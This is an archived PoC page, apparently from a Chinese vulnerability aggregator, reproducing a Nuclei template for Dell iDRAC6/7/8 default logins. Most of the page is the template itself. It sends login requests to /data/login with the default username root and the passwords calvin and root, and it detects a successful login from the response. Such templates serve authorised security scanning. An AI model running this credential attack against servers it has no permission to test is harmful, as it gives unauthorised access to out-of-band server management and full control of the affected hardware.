---
title: 'dell-idrac-default-login: Dell iDRAC6/7/8 Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: dell-idrac-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rNZQWXfxGKXkHO3_HMonbnwGqj03eqV8cYduZU2bgitrj7Tn5xgOHGAt8cbRguJnogkD74sTgm5US0FnR_6GDdkcyUNtohQ
references:
- https://www.dell.com/support/kbdoc/en-us/000133536/dell-poweredge-what-is-the-default-username-and-password-for-idrac
- https://medium.com/@webhostingprime.com/default-idrac-password-dell-idrac-default-login-details-f9478d248bc2
- https://enterpriseadmins.blogspot.com/2013/04/dell-idrac-6-default-username-and.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac-default-login.yaml
- https://www.ibm.com/support/pages/default-username-and-password-idrac-integrated-dell-remote-access-controller
- https://forums.servethehome.com/index.php?resources/dell-idrac-default-login-and-password.17/
- https://serverfault.com/questions/512752/what-are-the-idrac-7-default-settings
- https://www.dell.com/support/contents/en-us/videos/videoplayer/how-to-log-in-to-idrac9-with-the-default-password/6336297377112
- https://en.wikipedia.org/wiki/Dell_DRAC
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/dell_idrac/
- https://s4e.io/tools/dell-idrac6-7-8-default-login-scanner
---

# dell-idrac-default-login: Dell iDRAC6/7/8 Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rNZQWXfxGKXkHO3_HMonbnwGqj03eqV8cYduZU2bgitrj7Tn5xgOHGAt8cbRguJnogkD74sTgm5US0FnR_6GDdkcyUNtohQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dell-idrac-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dell iDRAC6/7/8 default login information was discovered. The default iDRAC username and password are widely known, and any user with access to the server could change the default password.

## PoC

```yaml
id: dell-idrac-default-login

info:
  name: Dell iDRAC6/7/8 Default Login
  author: kophjager007,megamansec
  severity: high
  description: Dell iDRAC6/7/8 default login information was discovered. The default iDRAC username and password are widely known, and any user with access to the server could change the default password.
  reference:
    - https://securityforeveryone.com/tools/dell-idrac6-7-8-default-login-scanner
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 2
  tags: dell,idrac,default-login,vuln

http:
  - raw:
      - |
        POST /data/login HTTP/1.1
        Host: {{Hostname}}

        user={{username}}&password={{password}}

    payloads:
      username:
        - root
      password:
        - calvin
        - root
    attack: clusterbomb

    headers:
      Content-Type: "application/x-www-form-urlencode"
      Referer: "{{BaseURL}}/login.html"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '<authResult>0</authResult>'
# digest: 4a0a00473045022100a55ec15d71d8171ebd6f721cfff13c44599f4205c7dcfad67c458e6278e3f14102202af405ea894e2f2e54fd108bbed019ffa1c9d40a185b4b56998d7eaa2d597bb0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dell-idrac-default-login-dell-idrac6-7-8-default-login.yaml`](../../pocs/2025/2025_dell-idrac-default-login-dell-idrac6-7-8-default-login.yaml)


## 参考链接

- https://www.dell.com/support/kbdoc/en-us/000133536/dell-poweredge-what-is-the-default-username-and-password-for-idrac
- https://medium.com/@webhostingprime.com/default-idrac-password-dell-idrac-default-login-details-f9478d248bc2
- https://enterpriseadmins.blogspot.com/2013/04/dell-idrac-6-default-username-and.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-idrac-default-login.yaml
- https://www.ibm.com/support/pages/default-username-and-password-idrac-integrated-dell-remote-access-controller
- https://forums.servethehome.com/index.php?resources/dell-idrac-default-login-and-password.17/
- https://serverfault.com/questions/512752/what-are-the-idrac-7-default-settings
- https://www.dell.com/support/contents/en-us/videos/videoplayer/how-to-log-in-to-idrac9-with-the-default-password/6336297377112
- https://en.wikipedia.org/wiki/Dell_DRAC
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/dell_idrac/
- https://s4e.io/tools/dell-idrac6-7-8-default-login-scanner
